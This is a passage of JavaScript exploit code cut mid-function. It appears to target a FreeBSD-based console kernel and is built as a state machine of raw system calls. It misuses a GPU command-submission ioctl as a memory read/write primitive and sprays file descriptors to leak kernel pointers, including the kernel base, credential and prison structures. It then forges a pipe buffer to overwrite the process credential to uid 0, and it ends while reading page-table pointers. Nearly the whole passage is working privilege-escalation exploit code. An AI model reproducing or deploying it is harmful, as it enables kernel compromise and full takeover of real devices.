          w32(mapAddr + 0x00, 0xC0055000);
          w32(mapAddr + 0x04, 0x8C00C000);
          w32(ibdVa + 0x00, 0xC0023F00);
          w32(ibdVa + 0x04, mapAddr % 4294967296);
          w32(ibdVa + 0x08, Math.floor(mapAddr / 4294967296));
          w32(ibdVa + 0x0C, 7);
          w32(subVa + 0x00, 0);
          w32(subVa + 0x04, 1);
          w32(subVa + 0x08, ibdVa % 4294967296);
          w32(subVa + 0x0C, Math.floor(ibdVa / 4294967296));
          w32(tsVa + 0x00, 0);
          w32(tsVa + 0x04, 0);
          w32(tsVa + 0x08, 100000000);
          w32(tsVa + 0x0C, 0);
          w32(bufVa, 0x11223344);
          w32(bufVa + 4, 0x55667788);
          w32(dstVa, 0);
          w32(dstVa + 4, 0);
          setCmd(bufVa, dstVa, 8);
          req(54, gcFd, 0xC0108102, subVa, 0, 0, 0);
          st = 8;
          break;
        case 8:
          req(240, tsVa, 0, 0, 0, 0, 0);
          st = 9;
          break;
        case 9:
          rq(dstVa);
          sb('KRECON_DQ115_DMA', 'dst=' + h32(R_HI) + ':' + h32(R_LO) + '|ok=' + (R_LO === 0x11223344 && R_HI === 0x55667788 ? 1 : 0));
          req(482, 1, 0x202, 0x1ff, 0, 0, 0);
          st = 10;
          break;
        case 10:
          victimFd = numAt(0);
          for (fi = 0; fi < 1024; fi++) w32(bufVa + fi * 4, 0x41414141);
          req(480, victimFd, 0xc0000, 0, 0, 0, 0);
          st = 11;
          break;
        case 11:
          req(476, victimFd, bufVa, 0x1000, 0, 0, 0);
          req(476, victimFd, bufVa, 0x1000, 0x1000, 0, 0);
          req(476, victimFd, bufVa, 0x1000, 0x2000, 0, 0);
          req(476, victimFd, bufVa, 0x1000, 0x3000, 0, 0);
          st = 12;
          break;
        case 12:
          sb('KRECON_DQ115_VICTIM', 'victimFd=' + victimFd + '|pw=' + h32(resB[0]) + ',' + h32(resB[2]) + ',' + h32(resB[4]) + ',' + h32(resB[6]) + '|shmFd=' + shmFd + '|gcFd=' + gcFd);
          req(477, 0, 0xc0000, 0x11, 0x2, victimFd, 0);
          st = 13;
          break;
        case 13:
          victimVa = numAt(0);
          sb('KRECON_DQ115_VMAP', 'va=' + pstr(0));
          wi = 0;
          st = 14;
          break;
        case 14:
          if (wi < 51) {
            setCmd(victimVa + chunkOff(wi), dstVa, 8);
            req(54, gcFd, 0xC0108102, subVa, 0, 0, 0);
            req(240, tsVa, 0, 0, 0, 0, 0);
            wi++;
          } else {
            sb('KRECON_DQ115_WARM', 'n=51');
            st = 15;
          }
          break;
        case 15:
          req(203, victimVa, 0xc0000, 0, 0, 0, 0);
          st = 16;
          break;
        case 16:
          mlLo = resB[0];
          mlHi = resB[1];
          req(74, victimVa, 0xc0000, 0x13, 0, 0, 0);
          st = 17;
          break;
        case 17:
          sb('KRECON_DQ115_ML_MP', 'ml=' + h32(mlHi) + ':' + h32(mlLo) + '|mp=' + pstr(0));
          for (di = 0; di < 2038; di++) req(41, shmFd, 0, 0, 0, 0, 0);
          st = 18;
          break;
        case 18:
          dupFirst = resB[0] >>> 0; dupLast = numAt(2037) >>> 0;
          sb('KRECON_DQ115_DUP', 'first=' + resB[0] + '|last=' + numAt(2037) + '|n=2038|df=' + dupFirst + '|dl=' + dupLast);
          req(480, victimFd, 0, 0, 0, 0, 0);
          req(41, shmFd, 0, 0, 0, 0, 0);
          req(6, victimFd, 0, 0, 0, 0, 0);
          st = 19;
          break;
        case 19:
          dupExtra = numAt(1) >>> 0;
          sb('KRECON_DQ115_FREE', 'ft=' + pstr(0) + '|dup2=' + pstr(1) + '|cl=' + pstr(2) + '|de=' + dupExtra);
          scanI = 0;
          entN = 0;
          st = 20;
          break;
        case 20:
          if (scanI < 51) {
            setCmd(victimVa + chunkOff(scanI), dstVa, 0x1000);
            req(54, gcFd, 0xC0108102, subVa, 0, 0, 0);
            req(240, tsVa, 0, 0, 0, 0, 0);
            st = 21;
          } else {
            st = 30;
          }
          break;
        case 21:
          var nz = 0, ptrs = 0, pays = 0, pso = -1, psq0lo = 0, psq0hi = 0;
          var firstPaySo = -1, firstPayLo = 0, firstPayHi = 0;
          rq(dstVa); var w0lo = R_LO, w0hi = R_HI;
          rq(dstVa + 8); var w1lo = R_LO, w1hi = R_HI;
          for (so = 0; so + 0x18 <= 0x1000; so += 8) {
            rq(dstVa + so + 0x10);
            var w2lo = R_LO, w2hi = R_HI;
            if (w0lo !== 0 || w0hi !== 0 || w1lo !== 0 || w1hi !== 0 || w2lo !== 0 || w2hi !== 0) nz++;
            if (w1lo === 0xffffffff && w1hi === 0x020007ff && w2lo === 0x001fffff && w2hi === 0x04000000) {
              if (pays === 0) { firstPaySo = so; firstPayLo = w0lo; firstPayHi = w0hi; }
              pays++;
              if (totalPay === 0 && pso < 0) {
                sampleChunk = scanI; sampleOff = so; sampleq0lo = w0lo; sampleq0hi = w0hi;
              }
            }
            if (w0hi >= 0xffff8000) {
              if (!(w0hi === 0xffffffff && w0lo === 0xffffffff)) {
                ptrs++;
                if (pso < 0) { pso = so; psq0lo = w0lo; psq0hi = w0hi; }
              }
            }
            w0lo = w1lo; w0hi = w1hi; w1lo = w2lo; w1hi = w2hi;
          }
          if (pays > 0 && entN < 24) {
            entI[entN] = scanI; entOff[entN] = firstPaySo; entLo[entN] = firstPayLo; entHi[entN] = firstPayHi; entN++;
          }
          if (pays > 0) { totalPay += pays; payChunks++; }
          if (ptrs > 0) { totalPtr += ptrs; ptrChunks++; }
          if (nz > 0) nzChunks++;
          sb('KRECON_DQ115_SC', 'i=' + scanI + '|nz=' + nz + '|p=' + pays + '|ptr=' + ptrs + '|so=' + h32(pso) + '|sq=' + h32(psq0hi) + ':' + h32(psq0lo));
          scanI++;
          st = 20;
          break;
        case 30:
          sb('KRECON_DQ115_SCAN', 'payChunks=' + payChunks + '|totalPay=' + totalPay + '|entN=' + entN + '|nzChunks=' + nzChunks + '|sChunk=' + sampleChunk + '|sOff=' + h32(sampleOff) + '|sq0=' + h32(sampleq0hi) + ':' + h32(sampleq0lo));
          K = entN < 18 ? entN : 18;
          fj = 0;
          st = 40;
          break;
        case 40:
          if (fj < K) {
            var fI = entI[fj], fBase = chunkOff(fI), fOff = entOff[fj], fLo = entLo[fj], fHi = entHi[fj];
            var vLo = (fLo - 0x14) >>> 0;
            var vHi = fLo < 0x14 ? (fHi - 1) >>> 0 : fHi;
            w32(bufVa, vLo); w32(bufVa + 4, vHi);
            setCmd(bufVa, victimVa + fBase + fOff, 8);
            req(74, victimVa + fBase, 0x4000, 0x33, 0, 0, 0);
            req(54, gcFd, 0xC0108102, subVa, 0, 0, 0);
            req(240, tsVa, 0, 0, 0, 0, 0);
            fj++;
          } else {
            st = 41;
          }
          break;
        case 41:
          nCand = 0;
          var cj, ck, cnum, cfd;
          for (cj = 0; cj < K; cj++) {
            for (ck = 0; ck < 7; ck++) {
              cnum = ck * 0x4000 + entOff[cj] - 8;
              if (cnum >= 0 && (cnum % 0x30) === 0) {
                cfd = cnum / 0x30;
                if (cfd >= 0 && cfd <= 0x83c && nCand < 250) {
                  candE[nCand] = cj; candFd[nCand] = cfd; nCand++;
                }
              }
            }
          }
          for (cj = 0; cj < nCand; cj++) req(92, candFd[cj], 3, 0, 0, 0, 0);
          st = 42;
          break;
        case 42:
          hitIdx = -1; hitVal = 0;
          var q1, cv;
          if (nCand === 0) {
            sb('KRECON_DQ115_FGETFL', 'ents=' + K + '|cands=0|fail=1');
            rj = 0;
            st = 96;
          } else {
            prefIdx = -1; prefVal = 0;
            for (q1 = 0; q1 < nCand; q1++) {
              cv = resB[q1 * 2] >>> 0;
              candVal[q1] = cv;
              var q1fd = candFd[q1];
              var q1own = (q1fd >= dupFirst && q1fd <= dupLast) || q1fd === shmFd || q1fd === gcFd || q1fd === dupExtra;
              if (q1own && cv > prefVal) { prefVal = cv; prefIdx = q1; }
              if (cv > hitVal) { hitVal = cv; hitIdx = q1; }
            }
            if (prefIdx >= 0 && prefVal > 0x10000) { hitIdx = prefIdx; hitVal = prefVal; }
            if (hitIdx < 0 || hitVal <= 0x10000) {
              sb('KRECON_DQ115_FGETFL', 'ents=' + K + '|cands=' + nCand + '|hit=' + hitIdx + '|hitVal=' + h32(hitVal) + '|fail=1');
              rj = 0;
              st = 96;
            } else {
              hitFd = candFd[hitIdx];
              nHitP = 0;
              for (q1 = 0; q1 < nCand; q1++) {
                if (candVal[q1] === hitVal && candFd[q1] === hitFd) {
                  var ej = candE[q1], seen = 0, q2;
                  for (q2 = 0; q2 < nHitP; q2++) if (hitP[q2] === ej) seen = 1;
                  if (!seen && nHitP < 24) hitP[nHitP++] = ej;
                }
              }
              activeJ = hitP[nHitP - 1];
              var hps = '';
              for (q1 = 0; q1 < nHitP; q1++) hps += (q1 ? ',' : '') + Math.round(hitP[q1]) + '@' + Math.round(entI[hitP[q1]]);
              sb('KRECON_DQ115_FGETFL', 'ents=' + K + '|cands=' + nCand + '|hit=' + hitIdx + '|hitFd=' + hitFd + '|hitVal=' + h32(hitVal) + '|hitP=' + nHitP + '|hps=' + hps);
              testPos = 0; foundAct = 0;
              st = (nHitP > 1) ? 43 : 46;
            }
          }
          break;
        case 43:
          if (testPos < 3 && nHitP > testPos + 1) {
            var tJ = hitP[testPos];
            w32(bufVa, entLo[tJ]); w32(bufVa + 4, entHi[tJ]);
            setCmd(bufVa, victimVa + chunkOff(entI[tJ]) + entOff[tJ], 8);
            req(54, gcFd, 0xC0108102, subVa, 0, 0, 0);
            req(240, tsVa, 0, 0, 0, 0, 0);
            req(92, hitFd, 3, 0, 0, 0, 0);
            st = 44;
          } else {
            st = 46;
          }
          break;
        case 44:
          var tvres = resB[4] >>> 0;
          if (tvres !== hitVal) { activeJ = hitP[testPos]; foundAct = 1; }
          testPos++;
          if (!foundAct && testPos < 3 && nHitP > testPos + 1) st = 43;
          else st = 46;
          break;
        case 46:
          rj = 0;
          st = 47;
          break;
        case 47:
          if (rj < K) {
            if (rj === activeJ) {
              rj++;
            } else {
              w32(bufVa, entLo[rj]); w32(bufVa + 4, entHi[rj]);
              setCmd(bufVa, victimVa + chunkOff(entI[rj]) + entOff[rj], 8);
              req(54, gcFd, 0xC0108102, subVa, 0, 0, 0);
              req(240, tsVa, 0, 0, 0, 0, 0);
              rj++;
            }
          } else {
            sb('KRECON_DQ115_ACTIVE', 'active=' + activeJ + '|chunk=' + entI[activeJ] + '|off=' + h32(entOff[activeJ]) + '|realFp=' + h32(entHi[activeJ]) + ':' + h32(entLo[activeJ]) + '|found=' + foundAct + '|nHitP=' + nHitP + '|K=' + K);
            rdIdx = 0;
            st = 50;
          }
          break;
        case 50:
          var bLo, bHi, toff2;
          if (rdIdx < 5) { bLo = entLo[activeJ]; bHi = entHi[activeJ]; toff2 = rdOff[rdIdx]; }
          else if (rdIdx < 7) { bLo = entLo[activeJ]; bHi = entHi[activeJ]; toff2 = (rdIdx === 5) ? 0x10 : 0x13; }
          else { bLo = fcredLo; bHi = fcredHi; toff2 = (rdIdx === 7) ? 0x2f : 0x33; }
          add64(bLo, bHi, toff2);
          var tLo = ALO, tHi = AHI;
          sub64(tLo, tHi, 0x24);
          w32(bufVa, ALO); w32(bufVa + 4, AHI);
          setCmd(bufVa, victimVa + chunkOff(entI[activeJ]) + entOff[activeJ], 8);
          req(54, gcFd, 0xC0108102, subVa, 0, 0, 0);
          req(240, tsVa, 0, 0, 0, 0, 0);
          req(92, hitFd, 3, 0, 0, 0, 0);
          st = 51;
          break;
        case 51:
          var rw = resB[4] >>> 0;
          rdRaw[rdIdx] = rw;
          rdIdx++;
          if (rdIdx === 5) {
            var r0 = dec32(rdRaw[0]), r1 = dec32(rdRaw[1]), r2 = dec32(rdRaw[2]);
            var r3 = rdRaw[3] >>> 0, r4 = rdRaw[4] >>> 0;
            fdataLo = r0; fdataHi = r1; fopsHi = r2;
            var o0 = (r3 >>> 8) & 255, o1 = (r3 >>> 16) & 255, o2 = (r3 >>> 24) & 255, o2b = r4 & 255, o3 = (r4 >>> 8) & 255;
            fopsLo = (o0 | (o1 << 8) | (o2 << 16) | (o3 << 24)) >>> 0;
            sb('KRECON_DQ115_LEAK', 'hitFd=' + hitFd + '|active=' + activeJ + '|realFp=' + h32(entHi[activeJ]) + ':' + h32(entLo[activeJ]) + '|fops=' + h32(fopsHi) + ':' + h32(fopsLo) + '|fdata=' + h32(fdataHi) + ':' + h32(fdataLo) + '|raw=' + h32(rdRaw[0]) + ',' + h32(rdRaw[1]) + ',' + h32(rdRaw[2]) + ',' + h32(rdRaw[3]) + ',' + h32(rdRaw[4]) + '|o2=' + o2 + '/' + o2b);
            st = 50;
          } else if (rdIdx === 7) {
            var fclRaw = rdRaw[5] >>> 0, fc3Raw = rdRaw[6] >>> 0;
            var fcLo = decPtrLow(fclRaw);
            var fc3 = decHigh3(fc3Raw, (fcLo >>> 24) & 255);
            fcredLo = fcLo;
            fcredHi = (((fc3 >>> 8) & 255) | (((fc3 >>> 16) & 255) << 8) | (((fc3 >>> 24) & 255) << 16) | 0xff000000) >>> 0;
            sb('KRECON_DQ115_FCRED', 'rawLo=' + h32(fclRaw) + '|raw3=' + h32(fc3Raw) + '|lo=' + h32(fcLo) + '|h3=' + h32(fc3) + '|fcred=' + h32(fcredHi) + ':' + h32(fcredLo));
            st = 50;
          } else if (rdIdx === 9) {
            var prARaw = rdRaw[7] >>> 0, prBRaw = rdRaw[8] >>> 0;
            var prA = dec32(prARaw), prB = dec32(prBRaw);
            var prisonLo = (((prA >>> 8) & 255) | (((prA >>> 16) & 255) << 8) | (((prA >>> 24) & 255) << 16) | ((prB & 255) << 24)) >>> 0;
            var prisonHi = (((prB >>> 8) & 255) | (((prB >>> 16) & 255) << 8) | (((prB >>> 24) & 255) << 16) | 0xff000000) >>> 0;
            sub64(prisonLo, prisonHi, 0x2e36fe0);
            var kbLo = ALO, kbHi = AHI;
            sb('KRECON_DQ115_PRISON', 'rawA=' + h32(prARaw) + '|rawB=' + h32(prBRaw) + '|prison=' + h32(prisonHi) + ':' + h32(prisonLo) + '|kbase=' + h32(kbHi) + ':' + h32(kbLo));
            st = 55;
          } else {
            st = 50;
          }
          break;
        case 55:
          var offA = entOff[activeJ];
          var kHit = Math.round((hitFd * 0x30 + 8 - offA) / 0x4000);
          var msel = 0;
          if (hitFd >= 10 && hitFd <= 2047 && offA + 0x30 + 0x18 <= 0x1000) msel = 1;
          else if (hitFd >= 11 && hitFd <= 2048 && offA >= 0x30) msel = -1;
          else if (hitFd < 10) {
            msel = 10 - hitFd;
            while (offA + msel * 0x30 + 0x18 > 0x1000) msel--;
            if (msel <= 0 || hitFd + msel < 10 || hitFd + msel > 2048) msel = 0;
          }
          if (msel === 0) { sb('KRECON_DQ115_TGTSEL', 'fail|hitFd=' + hitFd + '|off=' + h32(offA)); st = 72; break; }
          tgtFd = hitFd + msel;
          tgtOff = offA + msel * 0x30;
          if (tgtOff < 0 || tgtOff + 0x18 > 0x1000) { sb('KRECON_DQ115_TGTSEL', 'rangefail'); st = 72; break; }
          fillLastFd = -1;
          sb('KRECON_DQ115_TGTSEL', 'hitFd=' + hitFd + '|k=' + kHit + '|tgtFd=' + tgtFd + '|tgtOff=' + h32(tgtOff) + '|m=' + msel);
          pipeFdsVa = stage + 0x1e000;
          w32(pipeFdsVa, 0);
          w32(pipeFdsVa + 4, 0);
          st = 550;
          break;
        case 550:
          req(41, shmFd, 0, 0, 0, 0, 0);
          st = 551;
          break;
        case 551:
          var dfd = numAt(0);
          if (dfd < tgtFd) { fillLastFd = dfd; st = 550; }
          else { sb('KRECON_DQ115_FILL', 'u=' + fillLastFd + '|t=' + tgtFd + '|stop=' + dfd); st = 552; }
          break;
        case 552:
          req(6, tgtFd, 0, 0, 0, 0, 0);
          st = 553;
          break;
        case 553:
          sb('KRECON_DQ115_CLOSE', 'tgtFd=' + tgtFd + '|tgtOff=' + h32(tgtOff) + '|cl=' + pstr(0) + '|u=' + fillLastFd);
          if (fillLastFd < 0) { sb('KRECON_DQ115_FAIL', 'nofill'); st = 72; break; }
          req(6, fillLastFd, 0, 0, 0, 0, 0);
          st = 554;
          break;
        case 554:
          sb('KRECON_DQ115_CLOSEU', 'u=' + fillLastFd + '|clu=' + pstr(0));
          req(687, pipeFdsVa, 0, 0, 0, 0, 0);
          st = 57;
          break;
        case 57:
          rq(pipeFdsVa);
          rfd = R_LO;
          wfd = R_HI;
          sigFd = (wfd === tgtFd) ? wfd : ((rfd === tgtFd) ? rfd : -1);
          sb('KRECON_DQ115_PIPE2', 'rv=' + pstr(0) + '|rfd=' + rfd + '|wfd=' + wfd + '|sigFd=' + sigFd + '|tgtFd=' + tgtFd);
          req(20, 0, 0, 0, 0, 0, 0);
          st = 58;
          break;
        case 58:
          pid = resB[0] >>> 0;
          w32(pipeFdsVa + 8, pid);
          req(54, sigFd, 0x8004667c, pipeFdsVa + 8, 0, 0, 0);
          st = 59;
          break;
        case 59:
          sb('KRECON_DQ115_SIGIO', 'pid=' + h32(pid) + '|sigFd=' + sigFd + '|rfd=' + rfd + '|wfd=' + wfd + '|io=' + pstr(0));
          setCmd(victimVa + chunkOff(entI[activeJ]), dstVa, 0x1000);
          req(54, gcFd, 0xC0108102, subVa, 0, 0, 0);
          req(240, tsVa, 0, 0, 0, 0, 0);
          st = 60;
          break;
        case 60:
          rq(dstVa + tgtOff);
          pFpLo = R_LO;
          pFpHi = R_HI;
          sb('KRECON_DQ115_PFP', 'pipeFp=' + h32(pFpHi) + ':' + h32(pFpLo) + '|tgtOff=' + h32(tgtOff));
          if (pFpHi < 0xffff8000) {
            sb('KRECON_DQ115_BAD', 'pipeFp_bad');
            st = 72;
          } else {
            add64(pFpLo, pFpHi, 0);
            prepRead(ALO, AHI);
            st = 61;
          }
          break;
        case 61:
          rdA = resB[4] >>> 0;
          add64(pFpLo, pFpHi, 3);
          prepRead(ALO, AHI);
          st = 62;
          break;
        case 62:
          rdB = resB[4] >>> 0;
          pipeLo = decPtrLow(rdA);
          pipeHi = joinHi(decHigh3(rdB, (pipeLo >>> 24) & 255));
          sb('KRECON_DQ115_PIPE', 'pipe=' + h32(pipeHi) + ':' + h32(pipeLo) + '|rawA=' + h32(rdA) + '|rawB=' + h32(rdB));
          add64(pipeLo, pipeHi, 0xe0);
          prepRead(ALO, AHI);
          st = 63;
          break;
        case 63:
          rdC = resB[4] >>> 0;
          peerLo = decPtrLow(rdC);
          peerHi = pipeHi;
          sb('KRECON_DQ115_PEER', 'peer=' + h32(peerHi) + ':' + h32(peerLo) + '|raw=' + h32(rdC));
          add64(peerLo, peerHi, 0x13);
          prepRead(ALO, AHI);
          st = 64;
          break;
        case 64:
          rdD = resB[4] >>> 0;
          hiWordTmp = dec32(rdD);
          hiRawTmp = joinHi(hiWordTmp);
          if (hiRawTmp !== 0xffffffff && hiRawTmp !== 0) {
            add64(peerLo, peerHi, 0x10);
            prepRead(ALO, AHI);
            st = 65;
          } else if (hiRawTmp === 0xffffffff && hiWordTmp !== 0xffffffff) {
            add64(peerLo, peerHi, 0x0f);
            prepRead(ALO, AHI);
            st = 66;
          } else {
            sb('KRECON_DQ115_BUFMISS', 'rawD=' + h32(rdD) + '|hiWord=' + h32(hiWordTmp) + '|high=' + h32(hiRawTmp));
            st = 72;
          }
          break;
        case 65:
          rdE = resB[4] >>> 0;
          bufLo = decPtrLow(rdE);
          bufHi = joinHi(decHigh3(rdD, (bufLo >>> 24) & 255));
          sb('KRECON_DQ115_BUF', 'mode=aligned|buf=' + h32(bufHi) + ':' + h32(bufLo) + '|rawD=' + h32(rdD) + '|rawE=' + h32(rdE));
          add64(pFpLo, pFpHi, 11);
          prepRead(ALO, AHI);
          st = 67;
          break;
        case 66:
          rdE = resB[4] >>> 0;
          var shBuf = dec32(rdE);
          var shB0 = (shBuf >>> 8) & 255, shB1 = (shBuf >>> 16) & 255, shB2 = (shBuf >>> 24) & 255;
          bufLo = (shB0 | (shB1 << 8) | (shB2 << 16) | ((hiWordTmp & 255) << 24)) >>> 0;
          bufHi = joinHi(hiWordTmp);
          sb('KRECON_DQ115_BUF', 'mode=shifted|buf=' + h32(bufHi) + ':' + h32(bufLo) + '|rawD=' + h32(rdD) + '|rawE=' + h32(rdE));
          add64(pFpLo, pFpHi, 11);
          prepRead(ALO, AHI);
          st = 67;
          break;
        case 67:
          rdF = resB[4] >>> 0;
          hiWordTmp = dec32(rdF);
          hiRawTmp = joinHi(hiWordTmp);
          if (hiRawTmp === 0xffffffff && hiWordTmp !== 0xffffffff) {
            add64(pFpLo, pFpHi, 7);
            prepRead(ALO, AHI);
            st = 68;
          } else if (hiRawTmp !== 0xffffffff && hiRawTmp !== 0) {
            add64(pFpLo, pFpHi, 8);
            prepRead(ALO, AHI);
            st = 69;
          } else {
            sb('KRECON_DQ115_OPSMISS', 'rawF=' + h32(rdF) + '|hiWord=' + h32(hiWordTmp) + '|high=' + h32(hiRawTmp));
            st = 72;
          }
          break;
        case 68:
          rdG = resB[4] >>> 0;
          var shOps = dec32(rdG);
          var so0 = (shOps >>> 8) & 255, so1 = (shOps >>> 16) & 255, so2 = (shOps >>> 24) & 255;
          opsLo = (so0 | (so1 << 8) | (so2 << 16) | ((hiWordTmp & 255) << 24)) >>> 0;
          opsHi = joinHi(hiWordTmp);
          sb('KRECON_DQ115_OPS', 'mode=shifted|ops=' + h32(opsHi) + ':' + h32(opsLo) + '|rawF=' + h32(rdF) + '|rawG=' + h32(rdG));
          add64(pipeLo, pipeHi, 0xe8);
          prepRead(ALO, AHI);
          st = 71;
          break;
        case 69:
          rdG = resB[4] >>> 0;
          opsLo = decPtrLow(rdG);
          opsHi = joinHi(decHigh3(rdF, (opsLo >>> 24) & 255));
          sb('KRECON_DQ115_OPS', 'mode=aligned|ops=' + h32(opsHi) + ':' + h32(opsLo) + '|rawF=' + h32(rdF) + '|rawG=' + h32(rdG));
          add64(pipeLo, pipeHi, 0xe8);
          prepRead(ALO, AHI);
          st = 71;
          break;
        case 71:
          rdH = resB[4] >>> 0;
          pairLo = decPtrLow(rdH);
          pairHi = pipeHi;
          sb('KRECON_DQ115_OBJS', 'pipe=' + h32(pipeHi) + ':' + h32(pipeLo) + '|buf=' + h32(bufHi) + ':' + h32(bufLo) + '|ops=' + h32(opsHi) + ':' + h32(opsLo) + '|pair=' + h32(pairHi) + ':' + h32(pairLo) + '|peer=' + h32(peerHi) + ':' + h32(peerLo) + '|fcred=' + h32(fcredHi) + ':' + h32(fcredLo) + '|pipeFp=' + h32(pFpHi) + ':' + h32(pFpLo));
          st = 80;
          break;
        case 80:
          add64(fcredLo, fcredHi, 4);
          var tgtLo = ALO, tgtHi = AHI;
          buildFake(tgtLo, tgtHi, 0x84);
          req(4, wfd, stage + 0x12000, 0x400);
          st = 81;
          break;
        case 81:
          sb('KRECON_DQ115_PAYLOAD', 'wr=' + pstr(0) + '|wfd=' + wfd + '|rfd=' + rfd + '|hitFd=' + hitFd);
          w32(bufVa, bufLo); w32(bufVa + 4, bufHi);
          setCmd(bufVa, victimVa + chunkOff(entI[activeJ]) + entOff[activeJ], 8);
          req(54, gcFd, 0xC0108102, subVa, 0, 0, 0);
          req(240, tsVa, 0, 0, 0, 0, 0);
          st = 82;
          break;
        case 82:
          req(3, hitFd, stage + 0x12100, 0x84);
          st = 83;
          break;
        case 83:
          var rdRes = resB[0] >>> 0;
          rq(stage + 0x12100); var u0lo = R_LO, u0hi = R_HI;
          rq(stage + 0x12100 + 4); var u1 = R_LO;
          rq(stage + 0x12100 + 0xc); var u3 = R_LO;
          sb('KRECON_DQ115_UREAD', 'rd=' + h32(rdRes) + '|uid=' + h32(u0lo) + '|ruid=' + h32(u0hi) + '|ng=' + h32(u1) + '|q3=' + h32(u3));
          var ci;
          for (ci = 0; ci < 16; ci++) {
            rq(stage + 0x12100 + ci * 8);
            w32(stage + 0x12500 + ci * 8, R_LO);
            w32(stage + 0x12500 + ci * 8 + 4, R_HI);
          }
          rq(stage + 0x12100 + 0x80);
          w32(stage + 0x12500 + 0x80, R_LO);
          w32(stage + 0x12500 + 0x00, 0);
          w32(stage + 0x12500 + 0x04, 0);
          w32(stage + 0x12500 + 0x08, 0);
          w32(stage + 0x12500 + 0x10, 0);
          w32(stage + 0x12500 + 0x14, 0);
          w32(stage + 0x12500 + 0x54, 7);
          w32(stage + 0x12500 + 0x58, 0x48000000);
          w32(stage + 0x12500 + 0x5C, 0xffffffff);
          w32(stage + 0x12500 + 0x60, 0xffffffff);
          w32(stage + 0x12500 + 0x64, 0xffffffff);
          w32(stage + 0x12500 + 0x68, 0xffffffff);
          rq(stage + 0x12500 + 0x7C);
          w32(stage + 0x12500 + 0x7C, (R_LO | 0x80800000) >>> 0);
          req(4, hitFd, stage + 0x12500, 0x84);
          st = 84;
          break;
        case 84:
          sb('KRECON_DQ115_UWRITE', 'wr=' + pstr(0));
          req(24, 0, 0, 0, 0, 0, 0);
          req(25, 0, 0, 0, 0, 0, 0);
          st = 85;
          break;
        case 85:
          var q85u = resB[0] >>> 0, q85e = resB[2] >>> 0;
          sb('KRECON_DQ115_ROOT', 'uid=' + pstr(0) + '|euid=' + pstr(1) + '|u32=' + q85u + '|e32=' + q85e);
          if (q85u !== 0 || q85e !== 0) { sb('KRECON_DQ115_FAIL', 'root'); st = 72; break; }
          st = 90;
          break;
        case 86:
          var jx = resB[0] >>> 0;
          jxCreateFd = jx;
          sb('KRECON_DQ115_JITSHM', 'fd=' + pstr(0));
          if (jx >= 0x80000000) { sb('KRECON_DQ115_FAIL', 'jitshm533'); st = 72; break; }
          req(534, jx, 3, 0, 0, 0, 0);
          st = 87;
          break;
        case 87:
          var jxa = resB[0] >>> 0;
          jxAliasFd = jxa;
          sb('KRECON_DQ115_ALIAS', 'alias=' + pstr(0) + '|afd=' + jxa);
          if (jxa >= 0x80000000) { sb('KRECON_DQ115_FAIL', 'jitshm534'); st = 72; break; }
          st = 100;
          break;
        case 99:
          req(533, 0, 0x4000, 7, 0, 0, 0);
          st = 86;
          break;

        case 90:
          req(3, rfd, stage + 0x13000, 0x400);
          st = 91;
          break;
        case 91:
          sb('KRECON_DQ115_DRAIN', 'rd=' + pstr(0));
          prStep = 0;
          st = 92;
          break;
        case 92:
          if (prStep < 2) add64(pipeLo, pipeHi, prStep === 0 ? 0xd8 : 0xdb);
          else if (prStep < 8) {
            var poff2 = 0;
            if (prStep === 2) poff2 = 0;
            else if (prStep === 3) poff2 = 3;
            else if (prStep === 4) poff2 = 0x10;
            else if (prStep === 5) poff2 = 0x13;
            else if (prStep === 6) poff2 = 0x18;
            else poff2 = 0x1b;
            add64(sigLo, sigHi, poff2);
          } else add64(procLo, procHi, prStep === 8 ? 0x40 : 0x43);
          prepRead(ALO, AHI);
          st = 93;
          break;
        case 93:
          prRaw[prStep] = resB[4] >>> 0;
          prStep++;
          if (prStep === 2) {
            sigLo = decPtrLow(prRaw[0]);
            sigHi = joinHi(decHigh3(prRaw[1], (sigLo >>> 24) & 255));
            sb('KRECON_DQ115_SIGIO', 'sigio=' + h32(sigHi) + ':' + h32(sigLo) + '|raw=' + h32(prRaw[0]) + ',' + h32(prRaw[1]));
            st = (sigHi < 0xffff8000) ? 72 : 92;
          } else if (prStep === 4) {
            procLo = decPtrLow(prRaw[2]);
            procHi = joinHi(decHigh3(prRaw[3], (procLo >>> 24) & 255));
            sb('KRECON_DQ115_PROC', 'proc=' + h32(procHi) + ':' + h32(procLo) + '|raw=' + h32(prRaw[2]) + ',' + h32(prRaw[3]));
            st = (procHi < 0xffff8000) ? 72 : 92;
          } else if (prStep === 6) {
            var mrLo = decPtrLow(prRaw[4]);
            var mrHi = joinHi(decHigh3(prRaw[5], (mrLo >>> 24) & 255));
            add64(pipeLo, pipeHi, 0xd8); var expLo = ALO, expHi = AHI;
            var mrOk = (mrLo === expLo && mrHi === expHi) ? 1 : 0;
            sb('KRECON_DQ115_MYREF', 'ok=' + mrOk + '|myref=' + h32(mrHi) + ':' + h32(mrLo) + '|exp=' + h32(expHi) + ':' + h32(expLo));
            st = mrOk ? 92 : 72;
          } else if (prStep === 8) {
            var suLo = decPtrLow(prRaw[6]);
            var suHi = joinHi(decHigh3(prRaw[7], (suLo >>> 24) & 255));
            var suOk = (suLo === fcredLo && suHi === fcredHi) ? 1 : 0;
            sb('KRECON_DQ115_SUCRED', 'ok=' + suOk + '|ucred=' + h32(suHi) + ':' + h32(suLo));
            st = suOk ? 92 : 72;
          } else if (prStep === 10) {
            var puLo = decPtrLow(prRaw[8]);
            var puHi = joinHi(decHigh3(prRaw[9], (puLo >>> 24) & 255));
            var puOk = (puLo === fcredLo && puHi === fcredHi) ? 1 : 0;
            sb('KRECON_DQ115_PROCCRED', 'ok=' + puOk + '|ucred=' + h32(puHi) + ':' + h32(puLo));
            st = puOk ? 99 : 72;
          } else st = 92;
          break;
        case 100:
          add64(procLo, procHi, 0x200);
          qFakeRead(ALO, AHI, 8, 0x11000);
          st = 101;
          break;
        case 101:
          sb('KRECON_DQ115_VMREAD', 'rv=' + pstr(3) + '|dr=' + pstr(4));
          if (numAt(3) !== 8) { st = 72; break; }
          rq(stage + 0x11000); vmLo = R_LO; vmHi = R_HI;
          sb('KRECON_DQ115_VM', 'vmspace=' + h32(vmHi) + ':' + h32(vmLo));
          st = (vmHi < 0xffff8000) ? 72 : 102;
          break;
        case 102:
          qFakeRead(vmLo, vmHi, 0x340, 0x11000);
          st = 103;
          break;
        case 103:
          sb('KRECON_DQ115_VMBUF', 'rv=' + pstr(3) + '|dr=' + pstr(4));
          if (numAt(3) !== 0x340) { st = 72; break; }
          rq(stage + 0x11000 + 0x308); pml4Lo = R_LO; pml4Hi = R_HI;
